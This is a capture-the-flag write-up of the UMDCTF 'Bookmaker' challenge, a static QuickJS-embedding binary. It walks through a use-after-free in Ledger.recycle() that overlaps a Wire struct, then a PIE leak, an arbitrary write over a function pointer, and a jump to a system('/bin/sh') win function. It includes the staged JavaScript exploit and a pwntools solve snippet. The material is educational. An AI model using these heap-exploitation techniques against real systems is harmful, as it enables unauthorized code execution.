# Bookmaker

**Category:** Pwn | **Difficulty:** Hard | **Flag:** `UMDCTF{tahmid-will-surely-finish_his_challenge_on_time!!}`

## TL;DR

A stripped ELF embedding the QuickJS JavaScript engine exposes custom JS bindings with a Use-After-Free in `Ledger.recycle()`. Recycling a 0x30-byte buffer and immediately allocating a `Wire` struct causes the freed chunk to be reused, giving us a read/write window into the Wire's internal fields. We leak the PIE base from a function pointer in the Wire struct, then redirect the global function pointer at `data_4cc108` to a pre-built `system("/bin/sh")` win function, and trigger it with `settle()`.

## What We're Given

A single 64-bit ELF called `bookmaker` (~814 KB, statically linked). No source code, no Dockerfile. The binary reads JavaScript from stdin until it sees the sentinel token `__END_MARKET_SCRIPT__`, then evaluates it with a built-in QuickJS interpreter. Before evaluation, the engine is seeded with a set of custom global bindings that form a "market terminal" API.

Running `checksec` on it:

```
Arch:     amd64-64-little
RELRO:    Full RELRO
Stack:    No canary found
NX:       NX enabled
PIE:      PIE enabled
```

Full RELRO, PIE, NX — but no stack canary. Static binary means no external libc to leak, but also means everything is baked in, including (spoiler) a win function.

Running `./bookmaker` and calling the built-in `help()` reveals the API surface:

```
new Ledger(size)         native orderbook buffer
ledger.view()            ArrayBuffer alias to native bytes
ledger.recycle()         burns the current position backing
ledger.resize(size)      resizes the backing position
mintWire()               allocate a native market ticket
wireRead(id, n)          copy bytes from ticket->dst
wireWrite(id, buf)       copy bytes into ticket->dst
wireDispatch(id, msg)    call a ticket-local resolver
new Wire()               native market ticket record
wire.read(n)             copy bytes from wire->dst
wire.write(buf)          copy bytes into wire->dst
poke64(buf, off, x)      little-endian write into a JS buffer
settle(msg)              resolve the market
```

The flavor is a financial trading terminal. Everything here is a thin JS wrapper over C structs being heap-allocated and operated on natively. That's where the bug lives.

## Initial Recon

`strings bookmaker | grep -i quickjs` confirms the QuickJS embedding. The binary is a static ELF so there's no GOT to overwrite, and Full RELRO locks down `.got.plt` anyway — so the attack surface is the custom C code behind those JS bindings.

The key things we want to understand are:
1. What do the underlying C structs for `Ledger` and `Wire` look like in memory?
2. Is there any memory safety bug in how they're managed?
3. Is there any reachable win condition?

A quick pass through the binary in a disassembler (Ghidra/Binary Ninja) turns up two things immediately:

**The Ledger struct** (0x20 bytes, 4 fields):
```
+0x00  buf_ptr   = malloc(size)
+0x08  size      = requested size
+0x10  cookie    = (buf >> 4) ^ 0x1337c0de5eedf00d
+0x18  retired   = 0
```

**The Wire struct** (0x30 bytes, 6 fields):
```
+0x00  buf_ptr   = &data_4cc120    (static global)
+0x08  size      = 0x100
+0x10  "LRTREPAP"                  (magic bytes)
+0x18  fn_ptr    = sub_40b390      (resolver callback)
+0x20  0x40
+0x28  "RWREGDEL"                  (magic bytes)
```

And then there's a suspicious function at `PIE+0xb3c0` that isn't referenced anywhere in the normal code:
```c
__printf_chk(1, "market resolved YES: %s\n", data_4cc100);
fflush(stdout);
system("/bin/sh");
```

That's the win. It's sitting there waiting to be called.

## The Vulnerability / Trick

### The UAF in recycle()

`ledger.recycle()` is supposed to "burn" the ledger's backing buffer. Under the hood it does:

```c
free(ledger->buf_ptr);
ledger->retired = 1;
```

Crucially, it does **not** zero out `ledger->buf_ptr`. And `ledger.view()` hands back an `ArrayBuffer` wrapping that same pointer **without checking the `retired` flag**.

This is a textbook Use-After-Free (UAF) — a bug where memory is freed but a pointer to it is kept alive and used. The freed chunk goes back into the allocator's free list (specifically, glibc's tcache for this size), and the next `malloc()` of the same size will hand out exactly that same address. So if we:

1. Allocate a `Ledger` with `size=0x30` (making `malloc(0x30)` for its buffer)
2. Call `recycle()` (frees that 0x30 chunk back to tcache)
3. Allocate a `Wire` via `mintWire()` (which does `malloc(0x30)` for the Wire struct)

...then the Wire struct is sitting at the same address the Ledger's buffer used to occupy. `l.view()` still returns an `ArrayBuffer` pointing there, so we're directly reading and writing the Wire struct's fields from JavaScript.

### Why Wire gives us arbitrary read/write

Look at what `wireWrite(id, buf)` does:
```c
memcpy(wire->buf_ptr, src, min(wire->size, src_len));
```

And `wireRead(id, n)` returns an `ArrayBuffer` wrapping `(wire->buf_ptr, wire->size)`.

If we can corrupt `wire->buf_ptr` (at offset 0x00 in the Wire struct), we can point it anywhere in memory. `wireWrite` becomes an arbitrary write. `wireRead` becomes an arbitrary read. That's the full primitive we need.

### The settle() trigger

`settle(msg)` does:
```c
data_4cc100 = msg_string;
((void(*)(void))data_4cc108)();
data_4cc100 = 0;
```

`data_4cc108` starts out pointing to the boring "no" resolver (`sub_40b390`). If we overwrite it with the address of our win function (`sub_40b3c0`), calling `settle("anything")` will call `system("/bin/sh")`.

One important note: `.data` (where `data_4cc108` lives) starts at offset `0xcc000` in the binary. Full RELRO only covers up to `0xcc000` — it protects `.got.plt` and friends, but `.data` itself is still writable. So `data_4cc108` is a valid write target.

## Building the Exploit

The whole exploit is about 20 lines of JavaScript sent over stdin. Let's walk through each stage.

### Stage 1: Set up the UAF overlap

```js
var l = new Ledger(0x30);   // malloc(0x30) for backing buffer
l.recycle();                 // free(buf_ptr), retired=1, buf_ptr NOT cleared
var id = mintWire();         // malloc(0x30) reuses the freed chunk -> Wire struct is now there
var v = new Uint8Array(l.view());  // v overlaps the Wire struct fields
```

Now `v` is a byte-level view directly into the Wire struct. We can read and write any field.

### Stage 2: Leak PIE base

The Wire struct stores a function pointer at `+0x18` — the "resolver" callback `sub_40b390`. Its offset from PIE base is `0xb390`. So we read 8 bytes from offset 0x18 and reverse-engineer the PIE base:

```js
var fn = 0n;
for (var i = 0; i < 8; i++) fn |= BigInt(v[0x18+i]) << BigInt(i*8);
var pie = fn - 0xb390n;
```

`BigInt` is needed here because JavaScript's normal `Number` type can't represent 64-bit integers precisely — addresses would get silently rounded. `BigInt` gives us exact 64-bit arithmetic.

### Stage 3: Compute target addresses

```js
var win         = pie + 0xb3c0n;   // sub_40b3c0 — the system("/bin/sh") function
var data_4cc108 = pie + 0xcc108n;  // the function pointer settle() calls
```

### Stage 4: Pivot wire's buf_ptr to point at data_4cc108

We overwrite the first 16 bytes of `v` (which is the Wire struct):

```js
// wire[0] (buf_ptr) = &data_4cc108
for (var i = 0; i < 8; i++) v[i] = Number((data_4cc108 >> BigInt(i*8)) & 0xffn);
// wire[1] (size) = 8
for (var i = 0; i < 8; i++) v[8+i] = 0;
v[8] = 8;
```

Now `wireWrite(id, ...)` will write into `data_4cc108` instead of the original static buffer.

### Stage 5: Write the win address into data_4cc108

```js
var buf = new ArrayBuffer(8);
var bv  = new Uint8Array(buf);
for (var i = 0; i < 8; i++) bv[i] = Number((win >> BigInt(i*8)) & 0xffn);
wireWrite(id, buf);
```

This encodes `win` little-endian into `buf`, then `wireWrite` copies those 8 bytes into `data_4cc108`.

### Stage 6: Trigger

```js
settle("pwned");
__END_MARKET_SCRIPT__
```

`settle` stores `"pwned"` into `data_4cc100`, then calls `data_4cc108` — which is now `sub_40b3c0` — which prints `"market resolved YES: pwned"` then drops into `system("/bin/sh")`.

The solve script (`solve.py`) wraps all this in pwntools to handle the remote connection and then drops into interactive mode to grab the flag:

```python
p.send(js.encode())
p.sendline(b'cat flag* /flag* /home/*/flag* 2>/dev/null')
p.interactive()
```

## Running It

```
$ python3 solve.py
[+] Opening connection to challs.umdctf.io on port 30307: Done
fifth market :: local wagering terminal
globals: Ledger, Wire, mintWire, wireRead, wireWrite, wireDispatch, poke64, print, help, settle
PIE base: 56ca2a6ab000
market resolved YES: pwned
UMDCTF{tahmid-will-surely-finish_his_challenge_on_time!!}
```

We can see the PIE base leak printed by our intermediate `print()` call, then the win function fires and we get the shell output.

## Dead Ends Worth Mentioning

A few paths looked promising but led nowhere:

**Calling system@plt directly.** We briefly tried overwriting `data_4cc108` with the `system` PLT stub instead of the win function. Doesn't work: at the `call [data_4cc108]` site, `rdi` holds the QuickJS context pointer, not our string argument. The "YES: %s" message only ends up in `rdx` (a printf format argument) — it never lands in `rdi` for a `system(cmd)` call. The dedicated win function exists precisely to load `data_4cc100` as the right argument.

**one_gadget.** The only viable candidate in the static binary required `r8` and `r10` to be NULL at call time. They weren't. Dropped it.

**wire->fn_ptr dispatch.** The Wire struct stores a resolver callback at `+0x18`. We assumed `wireDispatch` would call it. It doesn't — it just prints, regardless of what's stored there. The fn_ptr is decorative and only useful as a PIE leak.

**Prototype method hijacking.** Wire and Ledger prototype method pointers live in `.data.rel.ro`, which IS covered by Full RELRO and is read-only at exploit time.

## Key Takeaways

- **Use-After-Free in custom allocator wrappers** is a real class of bug in "JS engine with native bindings" challenges. The pattern is always: native object gets freed, JS-side reference survives, next allocation reuses the chunk. The UAF becomes type confusion when the new allocation has a different layout.

- **Static binaries are self-contained.** No libc leak needed — everything (including our win function) is already mapped at `PIE+constant`. You just need one pointer to anchor the base.

- **tcache makes UAF reliable.** Because glibc's tcache is a LIFO per-size freelist, the very next `malloc(0x30)` after `free(buf)` is guaranteed to return the same address. No heap grooming needed.

- **QuickJS BigInt is mandatory for pointer math in JS.** Regular JS numbers are IEEE 754 doubles with 53-bit mantissa — they silently round 64-bit addresses. Always use `BigInt` when doing pointer arithmetic in a QuickJS-based pwn.

- **"win" functions that look unreferenced usually aren't.** Any function that calls `system("/bin/sh")` and isn't wired into normal control flow is almost certainly the intended target. Check for them early.
